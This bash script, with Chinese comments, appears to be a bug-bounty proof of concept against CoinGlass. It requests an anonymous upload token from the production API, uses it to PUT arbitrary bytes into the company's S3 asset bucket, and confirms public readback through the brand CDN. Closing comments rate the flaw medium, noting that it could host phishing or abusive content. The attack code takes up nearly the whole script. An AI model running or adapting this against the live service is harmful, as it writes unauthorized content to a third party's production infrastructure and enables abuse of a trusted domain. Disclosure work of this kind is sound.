#!/usr/bin/env bash
# CoinGlass 匿名上传令牌 → 生产 S3 资产桶任意写入 + 品牌 CDN 公开回读
# 前置：无需账号/Cookie/Origin/Referer；只需能出网访问 fapi.coinglass.com 与 cdn.coinglasscdn.com
# 用法：./coinglass_anon_oss_upload_token.sh [API_HOST] [CDN_HOST]
set -u

API="${1:-https://fapi.coinglass.com}"      # 或 https://capi.coinglass.com（两者都匿名签发）
CDN="${2:-https://cdn.coinglasscdn.com}"
c(){ curl -sS --noproxy '*' -m 20 "$@"; }   # 走平台代理会改写头/造出假 200，必须 --noproxy

# ── 1) 匿名取令牌：故意不带任何 Cookie / Origin ─────────────────────────────
resp=$(c "$API/coin-community/aliyun/oss/portraitImg/upload/token")
echo "[1] token resp: $resp"

upload_url=$(python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["uploadUrl"])' <<<"$resp") || exit 1
key=$(python3   -c 'import sys,json;print(json.load(sys.stdin)["data"]["key"])'       <<<"$resp")
host=$(python3  -c 'import sys,json;print(json.load(sys.stdin)["data"]["host"])'      <<<"$resp")
expire=$(python3 -c 'import sys,json;print(json.load(sys.stdin)["data"]["expire"])'   <<<"$resp")
echo "[1] host=$host key=$key expire_ms=$expire  (TTL 约 180s，PUT 必须在这个窗口内完成)"

# ── 2) 匿名 PUT 任意字节 ───────────────────────────────────────────────────
# 关键：Content-Type 被服务端写进签名，只能是 application/octet-stream。
#       换 image/png、text/html 等 → 403 SignatureDoesNotMatch（签名失配，不代表没有写权限）。
printf 'ARTEX-PROOF %s\n' "$(date -u +%FT%TZ)" > /tmp/proof.bin
echo "[2] PUT $(wc -c </tmp/proof.bin) bytes as application/octet-stream"
c -X PUT "$upload_url" \
  -H 'Content-Type: application/octet-stream' \
  --data-binary @/tmp/proof.bin \
  -D - -o /dev/null

# ── 3) 经品牌 CDN 匿名回读并比对 ──────────────────────────────────────────
echo "[3] readback via $CDN/$key"
c "$CDN/$key" -D /tmp/proof.hdr -o /tmp/proof.remote || true
grep -iE '^(HTTP/|content-type|content-length|etag|server|via|x-cache)' /tmp/proof.hdr
sha256sum /tmp/proof.bin /tmp/proof.remote
if cmp -s /tmp/proof.bin /tmp/proof.remote; then
  echo "[+] 回读字节完全一致：匿名可向生产资产 CDN 写入任意内容"
else
  echo "[-] 回读不一致/404：先确认未超 expire，再重试一次（CloudFront 首次回源延迟）"
fi

# ── 4) 边界速查（定级用）──────────────────────────────────────────────────
# · key 由服务端随机生成（user/image/<32hex>），不可控、不可预测他人 key
# · Content-Type 锁死 application/octet-stream → 不能被浏览器当 HTML/JS 渲染，故非存储型 XSS
# · presigned 仅授权该单 key 的 PutObject，无 ListBucket / DeleteObject / PutBucketWebsite
# · 结论：非预期写入 + 公开可读的品牌 CDN 内容托管（存储滥用/钓鱼落地/供应链信任滥用），medium
# · 投递原则：只写无害证明文件，不覆盖任何既有对象